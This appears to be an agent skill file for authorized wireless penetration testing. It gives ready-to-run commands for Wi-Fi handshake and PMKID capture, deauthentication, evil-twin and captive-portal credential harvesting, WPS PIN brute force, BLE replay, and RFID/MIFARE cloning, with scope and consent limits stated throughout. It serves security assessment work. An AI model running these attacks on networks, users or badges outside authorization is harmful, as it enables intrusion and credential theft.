---
name: wireless-attacks
description: Wireless / RF offensive assessment for AUTHORIZED engagements — Wi-Fi (WPA2/WPA3-SAE, WPA2-Enterprise/EAP, WPS, PMKID clientless capture, 4-way-handshake capture via deauth, evil-twin / rogue-AP / karma, captive-portal cred harvest, KRACK/FragAttacks awareness), Bluetooth Classic & BLE (enumeration, sniffing, GATT abuse, pairing/bonding weaknesses, BLE replay/relay), and RFID/NFC (125kHz clone, MIFARE Classic nested/darkside, NDEF abuse). Maps to aircrack-ng suite, hcxdumptool/hcxtools, hostapd-wpe/eaphammer/wifiphisher, bettercap, kismet, bluetoothctl/gatttool/bettercap-ble, Proxmark3, and hashcat modes (22000/16800/2500). Use for authorized wireless network tests, guest/corp Wi-Fi assessment, BLE/IoT device testing, or badge/access-control review — requires a wireless adapter with monitor/injection and PHYSICAL scope authorization.
sources: HackTricks, wireless-methodology
report_count: 0
---

## When to use & hard prerequisites
Use for an authorized wireless engagement. Requires: (1) explicit written scope covering RF/physical, (2) a monitor-mode + injection-capable adapter passed through to the toolbox, (3) staying on in-scope SSIDs/BSSIDs/BLE MACs only. Deauth and rogue-AP affect real users — only within an approved window and target set. Never attack neighbouring/third-party networks.

## Wi-Fi — recon
```bash
airmon-ng start wlan0                       # → wlan0mon (monitor mode)
airodump-ng wlan0mon                        # survey: BSSID, CH, ENC, ESSID, clients
airodump-ng -c <ch> --bssid <BSSID> -w cap wlan0mon   # target capture
```
Classify the target ENC: WPA2-PSK, WPA3-SAE (or transition), WPA2-Enterprise (EAP), or open/captive.

## WPA2-PSK — get the material, crack offline
- **PMKID (clientless)** — no client needed if AP has a PMKID:
```bash
hcxdumptool -i wlan0mon -o dump.pcapng --enable_status=1
hcxpcapngtool -o hash.22000 dump.pcapng     # hashcat mode 22000
```
- **4-way handshake** — force a client to reauth, capture EAPOL:
```bash
aireplay-ng --deauth 3 -a <BSSID> -c <CLIENT> wlan0mon   # targeted, minimal
# handshake lands in cap-01.cap → convert:
hcxpcapngtool -o hs.22000 cap-01.cap
```
- Crack offline (see `password-cracking`): `hashcat -m 22000 hash.22000 wordlist -r rules`.

## WPA3-SAE / transition
SAE (Dragonfly) resists offline cracking, BUT: test **WPA2/WPA3 transition-mode downgrade** (force WPA2 handshake), Dragonblood side-channel/timing (CVE-2019-9494/5) on unpatched APs, and management-frame handling. Report transition-mode as a downgrade risk.

## WPA2-Enterprise (EAP)
- Rogue-AP credential theft with **eaphammer / hostapd-wpe** (evil-twin presenting the same ESSID) → capture MSCHAPv2 challenge/response → crack with `asleap`/hashcat (mode 5500) → domain creds.
```bash
eaphammer --cert-wizard                     # gen certs
eaphammer -i wlan0mon --auth wpa-eap --essid CorpWiFi --creds
```
- Test EAP-TLS cert validation: clients that don't validate the server cert are phishable. Recommend server-cert pinning / EAP-TLS.

## Evil-twin / rogue-AP / captive portal (authorized)
`wifiphisher`, `bettercap` (`wifi.recon`, `ap` module), or `hostapd` + `dnsmasq` + a portal to harvest PSK/creds from users who join the look-alike SSID. Deauth the real AP to nudge clients. Only with explicit user-impact approval.

## WPS
```bash
wash -i wlan0mon                            # list WPS-enabled APs
reaver -i wlan0mon -b <BSSID> -vv           # PIN brute (Pixie-Dust: -K 1 for offline)
bully / pixiewps                            # Pixie-Dust offline PIN recovery
```

## Bluetooth / BLE
- Discover: `bluetoothctl scan on`, `hcitool lescan`, `bettercap` `ble.recon`, Kismet.
- BLE GATT: `gatttool`/`bettercap ble.enum` → enumerate services/characteristics → read/write unauth characteristics (locks, wearables, IoT). Test for cleartext, no-auth writes, static passkeys, and replayable commands (capture with an nRF/Ubertooth, replay with `ble.write`).
- Classic BT: SDP enum, legacy pairing PIN weaknesses, BlueBorne-era CVEs on unpatched stacks.

## RFID / NFC (badge / access control)
- **125 kHz (EM4100/HID Prox)**: read + clone with Proxmark3 (`lf search`, `lf hid clone`).
- **13.56 MHz MIFARE Classic**: recover keys with `nested`/`darkside`/`hardnested` (Proxmark3 / libnfc `mfoc`/`mfcuk`) → dump/clone. MIFARE DESFire/Ultralight → check for default keys, unauth NDEF write, tag replay.

## Proof discipline
Deliver: captured hash/handshake file + offline crack result (or documented failure), rogue-AP consent + harvested-cred evidence (redacted), BLE/RFID clone-and-replay demonstration. Log timestamps and exact BSSIDs/MACs. Never leave a rogue AP or cloned badge active after the test.

## References
- HackTricks: pentesting-wifi, radio-hacking (BLE, RFID/NFC, Proxmark3).
- Tooling: aircrack-ng, hcxdumptool/hcxtools, eaphammer/hostapd-wpe, wifiphisher, bettercap, kismet, reaver/bully/pixiewps, bluetoothctl/gatttool, Proxmark3, libnfc (mfoc/mfcuk), hashcat (22000/16800/2500/5500).
